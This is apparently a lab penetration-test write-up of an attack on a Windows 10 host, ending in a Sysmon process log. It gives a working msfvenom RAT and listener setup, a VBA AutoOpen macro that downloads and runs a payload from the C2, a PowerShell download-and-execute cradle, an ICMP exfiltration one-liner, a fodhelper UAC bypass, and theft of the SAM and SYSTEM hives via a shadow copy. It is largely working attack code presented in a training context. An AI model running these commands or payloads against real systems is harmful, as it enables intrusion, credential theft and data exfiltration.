# Penetration Test Report: First Campaign

**Date:** October 5, 2026

**Tester:** Jacob Greeley

**Target Host:** Windows 10 Machine

**Objective:** Validate internal lateral movement and privilege escalation controls.

## 1. Executive Summary

In this exercise I will be performing Red Team operation involving initial access, reconnaissance, data exfiltration, and local privilege escalation. The exercise requires me to document my methodology in a formal penetration testing report and articulate the technical weaknesses exploited during each phase.


## 2. Methodology

### Phase 0: RAT Development
**Premise:** Create and explain the options used to create a RAT and set up a listener


**Commands Used:**


```bash
# Creates the rat
msfvenom -p windows/meterpreter/reverse_https LHOST=10.0.17.36 LPORT=12345 -f exe Tomfoolery.exe

msfvenom -p windows/meterpreter/reverse_https LHOST=10.0.17.36 LPORT=12345 -f exe Tomfoolery.exe
```

<img width="666" height="210" alt="image" src="https://github.com/user-attachments/assets/ae48ccdf-d7a5-476e-b32e-809f500bdc5a" />



```bash
#Sets up the listener

msfconsole -q
use exploit/multi/hadler
set PAYLOAD windows/meterpreter/reverse_https #Sets the payload to match the meterpeter module set in the RATs
set LHOST 10.0.17.36 #Sets the LHOST to match the one in the RATs which is the C2
set LPORT 12345  #Sets the LPORT to a high port and matches with RATs
exploit -j
```

<img width="486" height="253" alt="image" src="https://github.com/user-attachments/assets/e8cf04a5-2a84-445e-87a8-b7f3cca030e6" />


### Phase 1: Initial Access
**Vector:** Spearphishing Attachment (VBA Macro)
**Premise:** A malicious PDF disguised as an invoice was delivered to the target user.

**Commands Used:**


```
Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String
    
    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://10.0.17.36:7000/1.exe"
    strPath = Environ("USERPROFILE") & "\Documents\launcher.exe"
    ' ---------------------

    
    ' 1. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send
    
    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If
    
    ' 2. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close
    
    ' 3. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If
    
    ' 4. Run File
    Set objShell = CreateObject("WScript.Shell")
    ' Use cmd /c to ensure proper batch execution
    objShell.Run "cmd /c """ & strPath & """", 0, False
    
    Exit Sub

ErrHandler:
    MsgBox "ERROR " & Err.Number & ": " & Err.Description, vbCritical
End Sub


```

**Deployment**

Opening the doc:

<img width="730" height="422" alt="image" src="https://github.com/user-attachments/assets/d70cce12-72ee-4c85-9326-ab99aa4345c5" />

Opened the doc:

<img width="817" height="579" alt="image" src="https://github.com/user-attachments/assets/78eeeb3b-9cb6-443e-9026-00420deef32d" />

**Verification**

The machine requested 1.exe

<img width="582" height="142" alt="image" src="https://github.com/user-attachments/assets/da25617e-a8c7-4603-b738-0e33dd913df1" />


Session Started:

<img width="897" height="269" alt="image" src="https://github.com/user-attachments/assets/48d4f380-a0d8-437b-9677-158d38e781bc" />

**Report Section**

**Chosen Access Vector:**

To gain access, I decided to go with social engineering. I had a doc with a Auto Open Macro attached to it, when the user opened it, it allowed me to gain a foot hold into the machine.

**Initial Session Output Breakdown:**

<img width="879" height="63" alt="image" src="https://github.com/user-attachments/assets/f85e39cb-9e7e-42e1-8194-eb85acf7d56c" />

ID: This is the session number and shows that it is the first active session that was created

Name: This is where a custom label could be set for the session

Type: Tells what payload is running on the victims machine

Information: displays the targets machines name and the username of the compromised account with privilege level

Connection: tells how the data flows between you and the target

**CLI commands used to verify foothood:**

```
sessions 1
getuid
sysinfo
```

<img width="414" height="193" alt="image" src="https://github.com/user-attachments/assets/da340e4d-9f17-4f73-9a64-98a34589d193" />



### Phase 2: Enumeration
**Modules Executed:**

| Module | Command | Key Findings |
| :--- | :--- | :--- |
| sysinfo | `sysinfo` | Windows 10, Build 17763, x64 |
| ipconfig | `ipconfig` | The hardware MAC of the main network connection interface is bc:24:11:da:6a:b8 |
| netstat | `netstat` | all currrent processes and PIDs running |
| ps | `ps` | Did not Identify any Proccesses running through NT AUTHORITY, only saw champuser processes|

sysinfo:

<img width="351" height="106" alt="image" src="https://github.com/user-attachments/assets/fa17a718-190b-439f-a665-247ea1e0390f" />

ipconfig:

<img width="403" height="286" alt="image" src="https://github.com/user-attachments/assets/5d9d72d1-303c-4e50-898a-d773b9d6c83a" />


netstat:

<img width="641" height="530" alt="image" src="https://github.com/user-attachments/assets/46e21e23-6188-4435-84b2-d8fcaa4d2c91" />

ps:

<img width="857" height="499" alt="image" src="https://github.com/user-attachments/assets/dfe17558-eda2-44e6-a996-31a29be5d424" />

**Custom Script:**
Deployed `enum666.ps1` to gather more system info. Outputs files are automatically zipped to `output_compressarchive.zip`.

<img width="900" height="172" alt="image" src="https://github.com/user-attachments/assets/3e111330-7bbe-4ebe-babc-8f7fa188c395" />

```

#command ran

powershell -nop -c "IEX(New-Object Net.WebCLient.DownloadString('http://10.0.17.36:7000/enum666.ps1')"

# powershell is the LOLBin used
# -nop tells powershell to not load the user's profile scripts, this makes it run faster and prevents customized configs from interfering
# -c tells powershell to execute the string inside the quation marks as a command
````

**Verification**

<img width="637" height="368" alt="image" src="https://github.com/user-attachments/assets/0d87ea7d-4a3b-4418-aae8-7538dcbfa79e" />


**Staging:**
Data compressed using previous script with `Compress-Archive -Path $OutFolder\*.txt -DestinationPath $OutFolder\output_compressarchive.zip`.

### Phase 3: Exfiltration
**Method:**  ICMP Tunneling
**Justification:** ICMP traffic is often allowed for network diagnostics and is rarely logged in detail by perimeter firewalls, unlike HTTP/HTTPS.

**Detection Risk:**
High volume of ICMP echo requests with large payloads may trigger IDS signatures for tunneling tools.

**Commands and Process**

Set up a ICMP Listener on the C2 to listen for ICMP echo requests

<img width="479" height="336" alt="image" src="https://github.com/user-attachments/assets/e614b734-d486-475e-9a18-96e110407eaf" />

Ran the following command to send the ICMP echo requests

```
$ping = New-Object System.Net.Networkinformation.ping; foreach($Data in Get-Content -Path "C:/temp/output_compressarchive.zip" -Encoding Byte -ReadCount 1024) { $ping.Send("10.0.17.36", 1500, $Data) }

```
<img width="977" height="477" alt="image" src="https://github.com/user-attachments/assets/99d06aea-c5ee-4676-b508-e82e0e52d48e" />


Unziped the compressed files

<img width="340" height="267" alt="image" src="https://github.com/user-attachments/assets/88814ae5-94ee-41c3-8798-9406eff8a371" />

Verified:

<img width="979" height="460" alt="image" src="https://github.com/user-attachments/assets/fa9c76ec-d407-4f42-b3de-ccf5114016e8" />


** Also ran local exploit suggester through metasploit**

<img width="964" height="454" alt="image" src="https://github.com/user-attachments/assets/863b7f23-e2b1-4545-84f2-b7d9e845ed5a" />

Exploit 3 I will use during phase 4

**More Info**

A organization could detect this if they configured a Intrusion Detection System to inspect ICMP payloads. It could be set up to look for random data or explicit file magic numbers such as PK.. header string of a ZIP archive

### Phase 4: Privilege Escalation

**Vulnerability:** UAC Bypass via Fodhelper

CVE Identifier:  It is technically a design flaw rather than a specific code defect


**Root Cause:**  

The root cause is lack of registry validation and auto-elevation inheritance withing the Windows Features on fodhelper.exe

**Exploit Mechanism:** 

The exploit bypasses UAC through registry hijacking and trusted process spoofing


```
use exploit/windows/local/bypassuac_fodhelper
set SESSION 1
set PAYLOAD windows/meterpreter/reverse_https
set LHOST 10.0.17.36
set LPORT 13345
exploit
getsystem
```
<img width="969" height="438" alt="image" src="https://github.com/user-attachments/assets/ef12709f-c625-41ad-b22a-d17bf3e4bb35" />

**Verification:**
```bash
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```
<img width="600" height="107" alt="image" src="https://github.com/user-attachments/assets/088093d3-84ba-4339-8e27-b683bc167726" />


In Phase 2 I found bypassuac_fodhelper was exploitable so I ran the exploit module for that to gain elevated access.

**C2 Verification (vssadmin):**
```bash
shell
wmic shadowcopy call create Volume="C:\"

vssadmin list shadows

```

<img width="738" height="394" alt="image" src="https://github.com/user-attachments/assets/db6f6e77-c416-4856-a3f1-f6fe1bdef402" />

**XTRA CRED**

```
shell
powershell
vssadmin list shadows
mklink /d C:\Users\Public\vsc_mount\ \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
Compress-Archive -Path "C:\Users\Public\vsc_mount\Windows\System32\config" -DestinationPath "C:\Users\Public\vsc_backup.zip" -Force
exit 
exit
download "C:\\Users\\Public\\vsc_backup.zip" "~/Downloads/vsc_backup.zip"

# Navigate to Downloads on C2

unzip vsc_backup.zip -d extracted_vsc_restored/
tree extracted_vsc_restored/


```
<img width="438" height="229" alt="image" src="https://github.com/user-attachments/assets/78c22953-3c93-4e7d-8b5e-20abca22b82c" />

I decided to only transfer the C:\Windows\System32\config\ directory from the shadow copy instead of the entire shadow copy, this is because this directory contains very important information like SAM (Security Account Manager) database, The SYSTEM Hive, and the SECURITY hive, the SAM + SYSTEM can give attacker full offline control over local system authentication

### Phase 5: Log Analysis
# firstcampaign — Attack-Related Process Creations (Sysmon Event ID 1)

Host: DESKTOP-64LA2VE (10.0.17.54) · C2: 10.0.17.36 · Times are Sysmon UtcTime (local EDT = UTC−4). PIDs in parentheses.

| Timestamp (UTC) | Process | Parent | Command Line |
| :--- | :--- | :--- | :--- |
| 2026-10-05 17:45:48 | `WINWORD.EXE` (516) | `explorer.exe` (6260) | `C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\champuser\Downloads\Normaldoc.docx" /o ` |
| 2026-10-05 17:45:50 | `cmd.exe` (6960) | `WINWORD.EXE` (516) | `C:\Windows\System32\cmd.exe" /c "C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-05 17:49:04 | `WINWORD.EXE` (2516) | `explorer.exe` (6260) | `C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\champuser\Downloads\Normaldoc.docx" /o ` |
| 2026-10-05 17:49:05 | `cmd.exe` (6684) | `WINWORD.EXE` (2516) | `C:\Windows\System32\cmd.exe" /c "C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-05 17:54:25 | `WINWORD.EXE` (2936) | `explorer.exe` (6260) | `C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\champuser\Downloads\Normaldoc.docx" /o ` |
| 2026-10-05 17:54:26 | `cmd.exe` (4372) | `WINWORD.EXE` (2936) | `C:\Windows\System32\cmd.exe" /c "C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-05 17:54:26 | `launcher.exe` (5644) | `cmd.exe` (4372) | `C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-05 19:08:01 | `cmd.exe` (6860) | `launcher.exe` (5644) | `C:\Windows\system32\cmd.exe` |
| 2026-10-05 19:13:56 | `powershell.exe` (1652) | `cmd.exe` (6860) | `powershell  -nop -c "IEX(New-Object Net.WebClient).DOwnloadString('http://10.0.17.36:7000/enum666.ps1')` |
| 2026-10-05 19:14:00 | `whoami.exe` (372) | `powershell.exe` (1652) | `C:\Windows\system32\whoami.exe" /all` |
| 2026-10-05 19:14:00 | `tasklist.exe` (5320) | `powershell.exe` (1652) | `C:\Windows\system32\tasklist.exe" /v` |
| 2026-10-05 19:14:03 | `NETSTAT.EXE` (4068) | `powershell.exe` (1652) | `C:\Windows\system32\NETSTAT.EXE" -ano` |
| 2026-10-05 19:14:03 | `net.exe` (1208) | `powershell.exe` (1652) | `C:\Windows\system32\net.exe" start` |
| 2026-10-05 19:14:03 | `net1.exe` (1936) | `net.exe` (1208) | `C:\Windows\system32\net1 start` |
| 2026-10-05 19:14:03 | `net.exe` (1168) | `powershell.exe` (1652) | `C:\Windows\system32\net.exe" user` |
| 2026-10-05 19:14:03 | `net1.exe` (5296) | `net.exe` (1168) | `C:\Windows\system32\net1 user` |
| 2026-10-05 19:14:03 | `net.exe` (5700) | `powershell.exe` (1652) | `C:\Windows\system32\net.exe" localgroup` |
| 2026-10-05 19:14:03 | `net1.exe` (4612) | `net.exe` (5700) | `C:\Windows\system32\net1 localgroup` |
| 2026-10-05 19:14:03 | `net.exe` (2472) | `powershell.exe` (1652) | `C:\Windows\system32\net.exe" localgroup administrators` |
| 2026-10-05 19:14:03 | `net1.exe` (4220) | `net.exe` (2472) | `C:\Windows\system32\net1 localgroup administrators` |
| 2026-10-05 19:14:03 | `ipconfig.exe` (6636) | `powershell.exe` (1652) | `C:\Windows\system32\ipconfig.exe" /all` |
| 2026-10-05 19:14:03 | `netsh.exe` (6284) | `powershell.exe` (1652) | `C:\Windows\system32\netsh.exe" advfirewall firewall show rule name=all` |
| 2026-10-05 19:14:04 | `ARP.EXE` (6128) | `powershell.exe` (1652) | `C:\Windows\system32\ARP.EXE" -a` |
| 2026-10-05 19:14:04 | `net.exe` (6068) | `powershell.exe` (1652) | `C:\Windows\system32\net.exe" use` |
| 2026-10-05 19:14:04 | `systeminfo.exe` (1276) | `powershell.exe` (1652) | `C:\Windows\system32\systeminfo.exe` |
| 2026-10-05 19:14:09 | `schtasks.exe` (4916) | `powershell.exe` (1652) | `C:\Windows\system32\schtasks.exe" /query /fo LIST /v` |
| 2026-10-05 19:14:10 | `net.exe` (4696) | `powershell.exe` (1652) | `C:\Windows\system32\net.exe" accounts` |
| 2026-10-05 19:14:10 | `net1.exe` (1964) | `net.exe` (4696) | `C:\Windows\system32\net1 accounts` |
| 2026-10-05 19:14:11 | `WMIC.exe` (2724) | `powershell.exe` (1652) | `C:\Windows\System32\Wbem\WMIC.exe" product get name,version,vendor` |
| 2026-10-05 19:14:15 | `net.exe` (6088) | `powershell.exe` (1652) | `C:\Windows\system32\net.exe" view /all` |
| 2026-10-05 19:26:10 | `powershell.exe` (4360) | `cmd.exe` (6860) | `powershell  ls` |
| 2026-10-05 19:40:30 | `cmd.exe` (1172) | `launcher.exe` (5644) | `C:\Windows\system32\cmd.exe` |
| 2026-10-05 19:40:36 | `powershell.exe` (7000) | `cmd.exe` (1172) | `powershell` |
| 2026-10-05 20:06:20 | `cscript.exe` (4824) | `launcher.exe` (5644) | `cscript "" -d -p ` |
| 2026-10-05 20:06:23 | `cscript.exe` (5204) | `launcher.exe` (5644) | `cscript "" -d -p ` |
| 2026-10-05 20:06:24 | `powershell.exe` (2128) | `launcher.exe` (5644) | `powershell.exe -EncodedCommand JgAoAFsAcwBjAHIAaQBwAHQAYgBsAG8AYwBrAF0AOgA6AGMAc…` |
| 2026-10-05 20:06:28 | `powershell.exe` (4544) | `launcher.exe` (5644) | `powershell.exe -EncodedCommand JgAoAFsAcwBjAHIAaQBwAHQAYgBsAG8AYwBrAF0AOgA6AGMAc…` |
| 2026-10-05 20:06:35 | `cscript.exe` (6012) | `launcher.exe` (5644) | `cscript "" -d -p ` |
| 2026-10-05 20:06:36 | `powershell.exe` (4724) | `launcher.exe` (5644) | `powershell -NoProfile -Command "$h = @{}; Get-ExecutionPolicy -List \| ForEach-Object { $h[$_.Scope.ToString()] = $_.ExecutionPolicy.ToString() }; $h \| ConvertTo-Json` |
| 2026-10-05 20:06:39 | `cmd.exe` (6172) | `launcher.exe` (5644) | `cmd.exe /c "echo. \| powershell get-host` |
| 2026-10-05 20:06:40 | `cmd.exe` (6692) | `cmd.exe` (6172) | `C:\Windows\system32\cmd.exe  /S /D /c" echo. ` |
| 2026-10-05 20:06:40 | `powershell.exe` (6960) | `cmd.exe` (6172) | `powershell  get-host` |
| 2026-10-05 20:06:41 | `cmd.exe` (4320) | `launcher.exe` (5644) | `cmd.exe /c "echo. \| powershell get-host` |
| 2026-10-05 20:06:42 | `cmd.exe` (4888) | `cmd.exe` (4320) | `C:\Windows\system32\cmd.exe  /S /D /c" echo. ` |
| 2026-10-05 20:06:42 | `powershell.exe` (2384) | `cmd.exe` (4320) | `powershell  get-host` |
| 2026-10-05 20:06:43 | `cmd.exe` (4660) | `launcher.exe` (5644) | `cmd.exe /c "echo. \| powershell get-host` |
| 2026-10-05 20:06:44 | `cmd.exe` (3960) | `cmd.exe` (4660) | `C:\Windows\system32\cmd.exe  /S /D /c" echo. ` |
| 2026-10-05 20:06:44 | `powershell.exe` (6560) | `cmd.exe` (4660) | `powershell  get-host` |
| 2026-10-05 20:06:45 | `cmd.exe` (5668) | `launcher.exe` (5644) | `cmd.exe /c "echo. \| powershell get-host` |
| 2026-10-05 20:06:45 | `cmd.exe` (4464) | `cmd.exe` (5668) | `C:\Windows\system32\cmd.exe  /S /D /c" echo. ` |
| 2026-10-05 20:06:45 | `powershell.exe` (5468) | `cmd.exe` (5668) | `powershell  get-host` |
| 2026-10-05 20:20:20 | `WerFault.exe` (6508) | `launcher.exe` (5644) | `C:\Windows\SysWOW64\WerFault.exe -u -p 5644 -s 1792` |
| 2026-10-05 20:20:56 | `WINWORD.EXE` (2492) | `explorer.exe` (6260) | `C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\champuser\Downloads\Normaldoc.docx" /o ` |
| 2026-10-05 20:20:57 | `cmd.exe` (6872) | `WINWORD.EXE` (2936) | `C:\Windows\System32\cmd.exe" /c "C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-05 20:20:57 | `launcher.exe` (6596) | `cmd.exe` (6872) | `C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-05 20:33:46 | `cmd.exe` (6540) | `launcher.exe` (6596) | `cmd.exe /c C:\Users\CHAMPU~1\AppData\Local\Temp\oNHIosVOMp.exe C:\Windows\system32\ualapi.dll C:\Users\CHAMPU~1\AppData\Local\Temp\GuwAXAMKpPD` |
| 2026-10-05 20:33:46 | `oNHIosVOMp.exe` (6428) | `cmd.exe` (6540) | `C:\Users\CHAMPU~1\AppData\Local\Temp\oNHIosVOMp.exe  C:\Windows\system32\ualapi.dll C:\Users\CHAMPU~1\AppData\Local\Temp\GuwAXAMKpPD` |
| 2026-10-05 20:36:47 | `cmd.exe` (6040) | `launcher.exe` (6596) | `cmd.exe /c C:\Users\CHAMPU~1\AppData\Local\Temp\oNHIosVOMp.exe C:\Windows\system32\ualapi.dll C:\Users\CHAMPU~1\AppData\Local\Temp\GuwAXAMKpPD` |
| 2026-10-05 20:36:47 | `oNHIosVOMp.exe` (6528) | `cmd.exe` (6040) | `C:\Users\CHAMPU~1\AppData\Local\Temp\oNHIosVOMp.exe  C:\Windows\system32\ualapi.dll C:\Users\CHAMPU~1\AppData\Local\Temp\GuwAXAMKpPD` |
| 2026-10-05 20:43:09 | `cmd.exe` (6368) | `launcher.exe` (6596) | `C:\Windows\system32\cmd.exe` |
| 2026-10-05 20:43:19 | `powershell.exe` (2780) | `cmd.exe` (6368) | `powershell` |
| 2026-10-05 20:44:02 | `net.exe` (5136) | `powershell.exe` (2780) | `C:\Windows\system32\net.exe" stop spooler` |
| 2026-10-05 20:44:02 | `net1.exe` (416) | `net.exe` (5136) | `C:\Windows\system32\net1 stop spooler` |
| 2026-10-05 20:45:24 | `shutdown.exe` (2528) | `powershell.exe` (2780) | `C:\Windows\system32\shutdown.exe" /r /t 0 /f` |
| 2026-10-05 21:02:36 | `WINWORD.EXE` (3604) | `explorer.exe` (4272) | `C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\champuser\Downloads\Normaldoc.docx" /o ` |
| 2026-10-05 21:02:40 | `cmd.exe` (1568) | `WINWORD.EXE` (3604) | `C:\Windows\System32\cmd.exe" /c "C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-05 21:03:19 | `WINWORD.EXE` (1700) | `explorer.exe` (4272) | `C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\champuser\Downloads\Normaldoc.docx" /o ` |
| 2026-10-05 21:03:20 | `cmd.exe` (1520) | `WINWORD.EXE` (1700) | `C:\Windows\System32\cmd.exe" /c "C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-05 21:04:51 | `WINWORD.EXE` (4440) | `explorer.exe` (4272) | `C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\champuser\Downloads\Normaldoc.docx" /o ` |
| 2026-10-05 21:04:52 | `cmd.exe` (2664) | `WINWORD.EXE` (4440) | `C:\Windows\System32\cmd.exe" /c "C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-05 21:06:10 | `WINWORD.EXE` (4336) | `explorer.exe` (4272) | `C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\champuser\Downloads\Normaldoc.docx" /o ` |
| 2026-10-05 21:06:12 | `cmd.exe` (5460) | `WINWORD.EXE` (4336) | `C:\Windows\System32\cmd.exe" /c "C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-05 21:06:12 | `launcher.exe` (5472) | `cmd.exe` (5460) | `C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-06 00:51:35 | `cmd.exe` (2540) | `launcher.exe` (5472) | `cmd.exe /c C:\Users\CHAMPU~1\AppData\Local\Temp\lyOZiuiCCaT.exe C:\Windows\system32\ualapi.dll C:\Users\CHAMPU~1\AppData\Local\Temp\gHTvkstMYH` |
| 2026-10-06 00:51:36 | `lyOZiuiCCaT.exe` (2636) | `cmd.exe` (2540) | `C:\Users\CHAMPU~1\AppData\Local\Temp\lyOZiuiCCaT.exe  C:\Windows\system32\ualapi.dll C:\Users\CHAMPU~1\AppData\Local\Temp\gHTvkstMYH` |
| 2026-10-06 01:22:34 | `WINWORD.EXE` (4648) | `explorer.exe` (2660) | `C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\champuser\Downloads\Normaldoc.docx" /o ` |
| 2026-10-06 01:22:37 | `cmd.exe` (3560) | `WINWORD.EXE` (4648) | `C:\Windows\System32\cmd.exe" /c "C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-06 01:22:38 | `launcher.exe` (5080) | `cmd.exe` (3560) | `C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-06 01:24:49 | `cmd.exe` (3948) | `launcher.exe` (5080) | `cmd.exe /c C:\Users\CHAMPU~1\AppData\Local\Temp\zWSgsQ.exe C:\Windows\system32\ualapi.dll C:\Users\CHAMPU~1\AppData\Local\Temp\OUIXVcaPzf` |
| 2026-10-06 01:24:49 | `zWSgsQ.exe` (1352) | `cmd.exe` (3948) | `C:\Users\CHAMPU~1\AppData\Local\Temp\zWSgsQ.exe  C:\Windows\system32\ualapi.dll C:\Users\CHAMPU~1\AppData\Local\Temp\OUIXVcaPzf` |
| 2026-10-06 01:25:04 | `cmd.exe` (5608) | `launcher.exe` (5080) | `cmd.exe /c shutdown /r` |
| 2026-10-06 01:25:04 | `shutdown.exe` (5576) | `cmd.exe` (5608) | `shutdown  /r` |
| 2026-10-06 01:31:39 | `WINWORD.EXE` (1100) | `explorer.exe` (4828) | `C:\Program Files\Microsoft Office\Root\Office16\WINWORD.EXE" /n "C:\Users\champuser\Downloads\Normaldoc.docx" /o ` |
| 2026-10-06 01:31:44 | `cmd.exe` (5164) | `WINWORD.EXE` (1100) | `C:\Windows\System32\cmd.exe" /c "C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-06 01:31:44 | `launcher.exe` (3468) | `cmd.exe` (5164) | `C:\Users\champuser\Documents\launcher.exe` |
| 2026-10-06 01:33:32 | `cscript.exe` (2040) | `launcher.exe` (3468) | `cscript "" -d -p ` |
| 2026-10-06 01:33:38 | `cscript.exe` (4456) | `launcher.exe` (3468) | `cscript "" -d -p ` |
| 2026-10-06 01:33:38 | `powershell.exe` (4504) | `launcher.exe` (3468) | `powershell.exe -EncodedCommand JgAoAFsAcwBjAHIAaQBwAHQAYgBsAG8AYwBrAF0AOgA6AGMAc…` |
| 2026-10-06 01:33:43 | `powershell.exe` (2440) | `launcher.exe` (3468) | `powershell.exe -EncodedCommand JgAoAFsAcwBjAHIAaQBwAHQAYgBsAG8AYwBrAF0AOgA6AGMAc…` |
| 2026-10-06 01:33:49 | `cscript.exe` (5412) | `launcher.exe` (3468) | `cscript "" -d -p ` |
| 2026-10-06 01:33:50 | `powershell.exe` (4928) | `launcher.exe` (3468) | `powershell -NoProfile -Command "$h = @{}; Get-ExecutionPolicy -List \| ForEach-Object { $h[$_.Scope.ToString()] = $_.ExecutionPolicy.ToString() }; $h \| ConvertTo-Json` |
| 2026-10-06 01:33:54 | `cmd.exe` (5276) | `launcher.exe` (3468) | `cmd.exe /c "echo. \| powershell get-host` |
| 2026-10-06 01:33:54 | `cmd.exe` (4836) | `cmd.exe` (5276) | `C:\Windows\system32\cmd.exe  /S /D /c" echo. ` |
| 2026-10-06 01:33:54 | `powershell.exe` (592) | `cmd.exe` (5276) | `powershell  get-host` |
| 2026-10-06 01:33:56 | `cmd.exe` (4856) | `launcher.exe` (3468) | `cmd.exe /c "echo. \| powershell get-host` |
| 2026-10-06 01:33:56 | `cmd.exe` (5684) | `cmd.exe` (4856) | `C:\Windows\system32\cmd.exe  /S /D /c" echo. ` |
| 2026-10-06 01:33:56 | `powershell.exe` (5240) | `cmd.exe` (4856) | `powershell  get-host` |
| 2026-10-06 01:33:58 | `cmd.exe` (3448) | `launcher.exe` (3468) | `cmd.exe /c "echo. \| powershell get-host` |
| 2026-10-06 01:33:58 | `cmd.exe` (3376) | `cmd.exe` (3448) | `C:\Windows\system32\cmd.exe  /S /D /c" echo. ` |
| 2026-10-06 01:33:58 | `powershell.exe` (4848) | `cmd.exe` (3448) | `powershell  get-host` |
| 2026-10-06 01:34:00 | `cmd.exe` (4372) | `launcher.exe` (3468) | `cmd.exe /c "echo. \| powershell get-host` |
| 2026-10-06 01:34:00 | `cmd.exe` (6128) | `cmd.exe` (4372) | `C:\Windows\system32\cmd.exe  /S /D /c" echo. ` |
| 2026-10-06 01:34:00 | `powershell.exe` (6048) | `cmd.exe` (4372) | `powershell  get-host` |
| 2026-10-06 01:38:36 | `cmd.exe` (1092) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:38:36 | `whoami.exe` (3008) | `cmd.exe` (1092) | `whoami  /groups` |
| 2026-10-06 01:40:16 | `cmd.exe` (4472) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:40:17 | `whoami.exe` (4416) | `cmd.exe` (4472) | `whoami  /groups` |
| 2026-10-06 01:40:17 | `cmd.exe` (652) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:40:17 | `whoami.exe` (5056) | `cmd.exe` (652) | `whoami  /groups` |
| 2026-10-06 01:40:17 | `cmd.exe` (4940) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:40:17 | `whoami.exe` (3172) | `cmd.exe` (4940) | `whoami  /groups` |
| 2026-10-06 01:40:17 | `cmd.exe` (5612) | `launcher.exe` (3468) | `C:\Windows\Sysnative\cmd.exe /c C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:40:17 | `fodhelper.exe` (3004) | `cmd.exe` (5612) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:40:17 | `fodhelper.exe` (1420) | `cmd.exe` (5612) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:40:18 | `fodhelper.exe` (5000) | `cmd.exe` (5612) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:40:18 | `powershell.exe` (1488) | `fodhelper.exe` (5000) | `C:\Windows\SysWOW64\WindowsPowershell\v1.0\powershell.exe" -nop -w hidden -c "IEX (Get-ItemProperty -Path HKCU:\Software\Classes\ms-settings\shell\open\command -Name gvnvmfqI).gvnvmfqI` |
| 2026-10-06 01:40:19 | `csc.exe` (188) | `powershell.exe` (1488) | `C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe" /noconfig /fullpaths @"C:\Users\champuser\AppData\Local\Temp\x3frypgn\x3frypgn.cmdline` |
| 2026-10-06 01:40:20 | `cvtres.exe` (1020) | `csc.exe` (188) | `C:\Windows\Microsoft.NET\Framework\v4.0.30319\cvtres.exe /NOLOGO /READONLY /MACHINE:IX86 "/OUT:C:\Users\CHAMPU~1\AppData\Local\Temp\RESFD03.tmp" "c:\Users\champuser\AppData\Local\Temp\x3frypgn\CSCB8B10923E8BC4EC4A84DA43A6851F91D.TMP` |
| 2026-10-06 01:40:21 | `WerFault.exe` (1220) | `powershell.exe` (1488) | `C:\Windows\SysWOW64\WerFault.exe -u -p 1488 -s 3004` |
| 2026-10-06 01:41:05 | `cmd.exe` (3956) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:41:06 | `whoami.exe` (372) | `cmd.exe` (3956) | `whoami  /groups` |
| 2026-10-06 01:41:06 | `cmd.exe` (1660) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:41:06 | `whoami.exe` (3204) | `cmd.exe` (1660) | `whoami  /groups` |
| 2026-10-06 01:41:06 | `cmd.exe` (2404) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:41:06 | `whoami.exe` (2392) | `cmd.exe` (2404) | `whoami  /groups` |
| 2026-10-06 01:41:06 | `cmd.exe` (3436) | `launcher.exe` (3468) | `C:\Windows\Sysnative\cmd.exe /c C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:41:06 | `fodhelper.exe` (3992) | `cmd.exe` (3436) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:41:06 | `fodhelper.exe` (1032) | `cmd.exe` (3436) | `C:\Windows\System32\fodhelper.exe` |
